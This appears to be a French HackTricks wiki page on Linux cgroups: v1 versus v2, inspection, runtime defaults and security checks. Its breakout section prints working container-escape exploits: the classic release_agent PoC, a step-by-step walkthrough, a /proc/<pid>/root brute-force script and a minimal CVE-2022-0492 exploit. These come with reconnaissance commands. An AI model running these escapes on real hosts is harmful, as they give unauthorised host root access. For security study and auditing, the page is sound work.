# cgroups

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Présentation

Les **groupes de contrôle** Linux sont le mécanisme du noyau utilisé pour regrouper des processus afin d’en comptabiliser, limiter et prioriser l’utilisation, et d’appliquer des règles. Si les espaces de noms servent principalement à isoler la vue des ressources, les cgroups servent surtout à régir **la quantité** de ces ressources qu’un ensemble de processus peut consommer et, dans certains cas, **les catégories de ressources** avec lesquelles ils peuvent interagir. Les conteneurs s’appuient constamment sur les cgroups, même si l’utilisateur ne les examine jamais directement, car presque tous les environnements d’exécution modernes doivent pouvoir indiquer au noyau « ces processus appartiennent à cette charge de travail, et voici les règles de ressources qui s’appliquent à eux ».

C’est pourquoi les moteurs de conteneurs placent chaque nouveau conteneur dans son propre sous-arbre de cgroups. Une fois l’arborescence des processus en place, l’environnement d’exécution peut plafonner la mémoire, limiter le nombre de PID, pondérer l’utilisation du processeur, réguler les entrées-sorties et restreindre l’accès aux périphériques. Dans un environnement de production, cela est essentiel à la fois pour assurer la sécurité dans un environnement multi-locataire et pour maintenir une bonne hygiène opérationnelle. Un conteneur dépourvu de contrôles de ressources pertinents peut épuiser la mémoire, inonder le système de processus ou monopoliser le processeur et les entrées-sorties, au point de déstabiliser l’hôte ou les charges de travail voisines.

Du point de vue de la sécurité, les cgroups sont importants à deux égards distincts. Premièrement, l’absence de limites de ressources ou des limites mal configurées facilitent les attaques par déni de service. Deuxièmement, certaines fonctionnalités des cgroups, en particulier dans les configurations **cgroup v1** plus anciennes, ont historiquement fourni de puissants mécanismes d’évasion lorsqu’elles étaient accessibles en écriture depuis un conteneur.

## <span class="translation-source-anchor" id="v1-vs-v2"></span>v1 et v2

Il existe deux grands modèles de cgroups. **cgroup v1** expose plusieurs hiérarchies de contrôleurs, et les descriptions d’exploits plus anciennes tournent souvent autour des sémantiques inhabituelles et parfois trop puissantes qu’on y trouve. **cgroup v2** introduit une hiérarchie plus unifiée et un comportement généralement plus cohérent. Les distributions modernes privilégient de plus en plus cgroup v2, mais des environnements mixtes ou anciens existent toujours ; les deux modèles restent donc pertinents lors de l’examen de systèmes réels.

Cette différence est importante, car certaines des histoires d’évasion de conteneur les plus célèbres, comme l’exploitation de **`release_agent`** dans cgroup v1, sont très spécifiquement liées au comportement des anciennes versions de cgroups. Un lecteur qui découvre un exploit lié aux cgroups sur un blogue et l’applique ensuite aveuglément à un système moderne utilisant uniquement cgroup v2 risque de mal comprendre ce qui est réellement possible sur la cible.

Pour les abus de l’entrée dans un espace de noms cgroup v2 impliquant un descripteur de migration hérité, voir [l’espace de noms cgroup](namespaces/cgroup-namespace.md#inherited-cgroup-v2-migration-descriptors).

## Inspection

Le moyen le plus rapide de savoir où se trouve votre shell actuel est le suivant :

```bash
cat /proc/self/cgroup
findmnt -T /sys/fs/cgroup
```

Le fichier `/proc/self/cgroup` indique les chemins des cgroups associés au processus actuel. Sur un hôte moderne utilisant cgroup v2, vous verrez souvent une entrée unifiée. Sur les hôtes plus anciens ou hybrides, vous pouvez voir plusieurs chemins de contrôleurs v1. Une fois le chemin connu, vous pouvez examiner les fichiers correspondants sous `/sys/fs/cgroup` pour consulter les limites et l’utilisation actuelle.

Sur un hôte utilisant cgroup v2, les commandes suivantes sont utiles :

```bash
ls -l /sys/fs/cgroup
cat /sys/fs/cgroup/cgroup.controllers
cat /sys/fs/cgroup/cgroup.subtree_control
```

Ces fichiers indiquent quels contrôleurs sont disponibles et lesquels sont délégués aux cgroups enfants. Ce modèle de délégation est important dans les environnements sans privilèges et gérés par systemd, où le moteur d’exécution ne peut contrôler qu’une partie des fonctionnalités cgroup effectivement déléguées par la hiérarchie parente.

## <span class="translation-source-anchor" id="lab"></span>Travaux pratiques

Pour observer les cgroups en pratique, vous pouvez exécuter un conteneur avec une limite de mémoire :

```bash
docker run --rm -it --memory=256m debian:stable-slim bash
cat /proc/self/cgroup
cat /sys/fs/cgroup/memory.max 2>/dev/null || cat /sys/fs/cgroup/memory.limit_in_bytes 2>/dev/null
```

Vous pouvez aussi essayer un conteneur avec une limite de PID :

```bash
docker run --rm -it --pids-limit=64 debian:stable-slim bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
```

Ces exemples sont utiles, car ils permettent de relier l’option du moteur d’exécution à l’interface des fichiers du noyau. Le moteur d’exécution n’applique pas la règle par magie : il écrit les paramètres cgroup pertinents, puis laisse le noyau les faire respecter pour l’arborescence des processus.

## <span class="translation-source-anchor" id="runtime-usage"></span>Utilisation à l’exécution

Docker, Podman, containerd et CRI-O s’appuient tous sur les cgroups dans leur fonctionnement normal. Les différences ne concernent généralement pas l’utilisation des cgroups, mais **les valeurs par défaut choisies**, **la façon dont ils interagissent avec systemd**, **le fonctionnement de la délégation sans privilèges** et **la part de la configuration contrôlée au niveau du moteur plutôt qu’à celui de l’orchestration**.

Dans Kubernetes, les demandes et les limites de ressources finissent par se traduire en configuration cgroup sur le nœud. Le chemin entre le YAML du Pod et l’application des règles par le noyau passe par le kubelet, le moteur d’exécution CRI et le moteur d’exécution OCI, mais les cgroups restent le mécanisme du noyau qui applique finalement la règle. Dans les environnements Incus/LXC, les cgroups sont également très utilisés, notamment parce que les conteneurs système présentent souvent une arborescence de processus plus riche et des exigences opérationnelles davantage semblables à celles d’une machine virtuelle.

## <span class="translation-source-anchor" id="misconfigurations-and-breakouts"></span>Erreurs de configuration et échappées

Le scénario classique de sécurité lié aux cgroups concerne le mécanisme **`release_agent` inscriptible de cgroup v1** . Dans ce modèle, si un attaquant pouvait écrire dans les bons fichiers cgroup, activer `notify_on_release` et contrôler le chemin enregistré dans `release_agent`, le noyau pourrait finir par exécuter un chemin choisi par l’attaquant dans les espaces de noms initiaux de l’hôte lorsque le cgroup devient vide. C’est pourquoi les anciens articles accordent tant d’attention aux droits d’écriture sur les contrôleurs cgroup, aux options de montage et aux conditions liées aux espaces de noms et aux capacités.

Même lorsque `release_agent` n’est pas disponible, les erreurs de configuration des cgroups restent importantes. Un accès trop large aux périphériques peut rendre les périphériques de l’hôte accessibles depuis le conteneur. L’absence de limites de mémoire et de PID peut transformer une simple exécution de code en déni de service de l’hôte. Une délégation insuffisante des cgroups dans les scénarios sans privilèges peut aussi induire les défenseurs en erreur en leur faisant croire qu’une restriction est en place alors que le moteur d’exécution n’a jamais réellement pu l’appliquer.

### <span class="translation-source-anchor" id="release_agent-background"></span>Contexte de `release_agent`

La technique `release_agent` ne s’applique qu’à **cgroup v1**. L’idée de base est que, lorsque le dernier processus d’un cgroup se termine et que `notify_on_release=1` est défini, le noyau exécute le programme dont le chemin est enregistré dans `release_agent`. Cette exécution a lieu dans les **espaces de noms initiaux de l’hôte**, ce qui fait d’un `release_agent` inscriptible un moyen de s’échapper d’un conteneur.

Pour que la technique fonctionne, l’attaquant a généralement besoin de :

- une hiérarchie **cgroup v1** accessible en écriture
- la possibilité de créer ou d’utiliser un cgroup enfant
- la possibilité de définir `notify_on_release`
- la possibilité d’écrire un chemin dans `release_agent`
- un chemin qui pointe vers un exécutable du point de vue de l’hôte

### <span class="translation-source-anchor" id="classic-poc"></span>PoC classique

Le PoC historique en une ligne est le suivant :<sup>[[1]](#references)</sup>

```bash
d=$(dirname $(ls -x /s*/fs/c*/*/r* | head -n1))
mkdir -p "$d/w"
echo 1 > "$d/w/notify_on_release"
t=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
touch /o
echo "$t/c" > "$d/release_agent"
cat <<'EOF' > /c
#!/bin/sh
ps aux > "$t/o"
EOF
chmod +x /c
sh -c "echo 0 > $d/w/cgroup.procs"
sleep 1
cat /o
```

Ce PoC écrit le chemin d’une charge utile dans `release_agent`, déclenche la libération du cgroup, puis lit le fichier de sortie généré sur l’hôte.

### <span class="translation-source-anchor" id="readable-walk-through"></span>Explication étape par étape

La même idée est plus facile à comprendre lorsqu’elle est décomposée en étapes.<sup>[[1]](#references)</sup>

1. Créer et préparer un cgroup accessible en écriture :

```bash
mkdir /tmp/cgrp
mount -t cgroup -o rdma cgroup /tmp/cgrp    # or memory if available in v1
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
```

2. Identifier le chemin sur l’hôte correspondant au système de fichiers du conteneur :

```bash
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
```

3. Déposer une charge utile qui sera visible depuis le chemin sur l’hôte :

```bash
cat <<'EOF' > /cmd
#!/bin/sh
ps aux > /output
EOF
chmod +x /cmd
```

4. Déclencher l’exécution en vidant le cgroup :

```bash
sh -c "echo $$ > /tmp/cgrp/x/cgroup.procs"
sleep 1
cat /output
```

Cela entraîne l’exécution de la charge utile sur l’hôte avec les privilèges root de l’hôte. Dans un véritable exploit, la charge utile écrit généralement un fichier de preuve, lance un shell inversé ou modifie l’état de l’hôte.

### <span class="translation-source-anchor" id="relative-path-variant-using-procpidroot"></span>Variante avec chemin relatif utilisant `/proc/<pid>/root`

Dans certains environnements, le chemin sur l’hôte vers le système de fichiers du conteneur n’est pas évident ou est masqué par le pilote de stockage. Dans ce cas, le chemin de la charge utile peut être exprimé via `/proc/<pid>/root/...`, où `<pid>` est un PID d’hôte appartenant à un processus du conteneur actuel. C’est le principe de la variante à force brute avec chemin relatif :<sup>[[2]](#references)</sup>

```bash
#!/bin/sh

OUTPUT_DIR="/"
MAX_PID=65535
CGROUP_NAME="xyx"
CGROUP_MOUNT="/tmp/cgrp"
PAYLOAD_NAME="${CGROUP_NAME}_payload.sh"
PAYLOAD_PATH="${OUTPUT_DIR}/${PAYLOAD_NAME}"
OUTPUT_NAME="${CGROUP_NAME}_payload.out"
OUTPUT_PATH="${OUTPUT_DIR}/${OUTPUT_NAME}"

sleep 10000 &

cat > ${PAYLOAD_PATH} << __EOF__
#!/bin/sh
OUTPATH=\$(dirname \$0)/${OUTPUT_NAME}
ps -eaf > \${OUTPATH} 2>&1
__EOF__

chmod a+x ${PAYLOAD_PATH}

mkdir ${CGROUP_MOUNT}
mount -t cgroup -o memory cgroup ${CGROUP_MOUNT}
mkdir ${CGROUP_MOUNT}/${CGROUP_NAME}
echo 1 > ${CGROUP_MOUNT}/${CGROUP_NAME}/notify_on_release

TPID=1
while [ ! -f ${OUTPUT_PATH} ]
do
  if [ $((${TPID} % 100)) -eq 0 ]
  then
    echo "Checking pid ${TPID}"
    if [ ${TPID} -gt ${MAX_PID} ]
    then
      echo "Exiting at ${MAX_PID}"
      exit 1
    fi
  fi
  echo "/proc/${TPID}/root${PAYLOAD_PATH}" > ${CGROUP_MOUNT}/release_agent
  sh -c "echo \$\$ > ${CGROUP_MOUNT}/${CGROUP_NAME}/cgroup.procs"
  TPID=$((${TPID} + 1))
done

sleep 1
cat ${OUTPUT_PATH}
```

L’astuce pertinente ici n’est pas la force brute en elle-même, mais la forme du chemin : `/proc/<pid>/root/...` permet au noyau de résoudre un fichier situé dans le système de fichiers du conteneur depuis l’espace de noms de l’hôte, même si le chemin de stockage direct sur l’hôte n’est pas connu à l’avance.

### <span class="translation-source-anchor" id="cve-2022-0492-variant"></span>Variante CVE-2022-0492

En 2022, la CVE-2022-0492 a montré que l’écriture dans `release_agent` sous cgroup v1 ne vérifiait pas correctement la présence de `CAP_SYS_ADMIN` dans l’espace de noms utilisateur **initial** . Cela a rendu la technique beaucoup plus accessible sur les noyaux vulnérables, car un processus de conteneur capable de monter une hiérarchie cgroup pouvait écrire dans `release_agent` sans avoir déjà les privilèges nécessaires dans l’espace de noms utilisateur de l’hôte.<sup>[[3]](#references)</sup>

Exploitation minimale :

```bash
apk add --no-cache util-linux
unshare -UrCm sh -c '
  mkdir /tmp/c
  mount -t cgroup -o memory none /tmp/c
  echo 1 > /tmp/c/notify_on_release
  echo /proc/self/exe > /tmp/c/release_agent
  (sleep 1; echo 0 > /tmp/c/cgroup.procs) &
  while true; do sleep 1; done
'
```

Sur un noyau vulnérable, l’hôte exécute `/proc/self/exe` avec les privilèges root de l’hôte.

Pour exploiter concrètement la situation, commencez par vérifier si l’environnement expose encore des chemins cgroup v1 accessibles en écriture ou un accès dangereux aux périphériques :

```bash
mount | grep cgroup
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null -exec ls -l {} \;
find /sys/fs/cgroup -maxdepth 3 -writable 2>/dev/null | head -n 50
ls -l /dev | head -n 50
```

Si `release_agent` est présent et accessible en écriture, vous êtes déjà dans le domaine des évasions par des mécanismes hérités :

```bash
find /sys/fs/cgroup -maxdepth 3 -name notify_on_release 2>/dev/null
find /sys/fs/cgroup -maxdepth 3 -name cgroup.procs 2>/dev/null | head
```

Si le chemin cgroup ne permet pas à lui seul de s’évader, son utilisation concrète suivante consiste souvent à provoquer un déni de service ou à effectuer de la reconnaissance :

```bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
cat /sys/fs/cgroup/memory.max 2>/dev/null
cat /sys/fs/cgroup/cpu.max 2>/dev/null
```

Ces commandes indiquent rapidement si la charge de travail peut lancer une bombe de processus, consommer agressivement de la mémoire ou exploiter une interface cgroup héritée accessible en écriture.

## <span class="translation-source-anchor" id="checks"></span>Vérifications

Lors de l’examen d’une cible, les vérifications des cgroups visent à déterminer quel modèle de cgroup est utilisé, si le conteneur voit des chemins de contrôleur accessibles en écriture et si d’anciens mécanismes d’évasion tels que `release_agent` sont pertinents.

```bash
cat /proc/self/cgroup                                      # Current process cgroup placement
mount | grep cgroup                                        # cgroup v1/v2 mounts and mount options
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null   # Legacy v1 breakout primitive
cat /proc/1/cgroup                                         # Compare with PID 1 / host-side process layout
```

Voici les éléments intéressants :

- Si `mount | grep cgroup` affiche **cgroup v1**, les anciens articles sur les évasions deviennent plus pertinents.
- Si `release_agent` existe et est accessible, cela mérite immédiatement une enquête plus approfondie.
- Si la hiérarchie cgroup visible est accessible en écriture et que le conteneur dispose également de capacités élevées, l’environnement mérite un examen beaucoup plus approfondi.

Si vous découvrez **cgroup v1**, des montages de contrôleurs accessibles en écriture et un conteneur doté de capacités élevées ou bénéficiant d’une protection seccomp/AppArmor faible, cette combinaison mérite une attention particulière. Les cgroups sont souvent considérés comme un sujet rébarbatif de gestion des ressources, mais ils ont historiquement fait partie de certaines des chaînes d’évasion de conteneur les plus instructives, précisément parce que la frontière entre le « contrôle des ressources » et l’« influence sur l’hôte » n’était pas toujours aussi nette qu’on le croyait.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Valeurs par défaut des runtimes

| Runtime / plateforme | État par défaut | Comportement par défaut | Affaiblissement manuel courant |
| --- | --- | --- | --- |
| Moteur Docker | Activé par défaut | Les conteneurs sont automatiquement placés dans des cgroups ; les limites de ressources sont facultatives, sauf si elles sont définies à l’aide d’options | en omettant `--memory`, `--pids-limit`, `--cpus`, `--blkio-weight` ; `--device` ; `--privileged` |
| Podman | Activé par défaut | `--cgroups=enabled` est la valeur par défaut ; les valeurs par défaut de l’espace de noms cgroup varient selon la version de cgroup (`private` avec cgroup v2, `host` dans certaines configurations cgroup v1) | `--cgroups=disabled`, `--cgroupns=host`, accès aux périphériques moins strict, `--privileged` |
| Kubernetes | Activé par défaut via l’environnement d’exécution | Les pods et les conteneurs sont placés dans des cgroups par l’environnement d’exécution du nœud ; le contrôle précis des ressources dépend de `resources.requests` / `resources.limits` | omission des demandes/limites de ressources, accès privilégié aux périphériques, mauvaise configuration de l’environnement d’exécution au niveau de l’hôte |
| containerd / CRI-O | Activé par défaut | les cgroups font partie de la gestion normale du cycle de vie | configurations directes de l’environnement d’exécution qui assouplissent les contrôles des périphériques ou exposent les interfaces inscriptibles obsolètes de cgroup v1 |

La distinction importante est que l’**existence des cgroups** est généralement la valeur par défaut, tandis que les **contraintes de ressources utiles** sont souvent facultatives, sauf si elles sont explicitement configurées.



## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Comprendre les échappées de conteneurs Docker](https://blog.trailofbits.com/2019/07/19/understanding-docker-container-escapes/)
- [2] [Évasion d’un conteneur privilégié - release_agent des groupes de contrôle](https://blog.ajxchapman.com/posts/2020/11/19/privileged-container-escape.html)
- [3] [Nouvelle vulnérabilité Linux CVE-2022-0492 affectant les cgroups : les conteneurs peuvent-ils s’échapper ?](https://unit42.paloaltonetworks.com/cve-2022-0492-cgroups/)
{{#include ../../../../banners/hacktricks-training.md}}
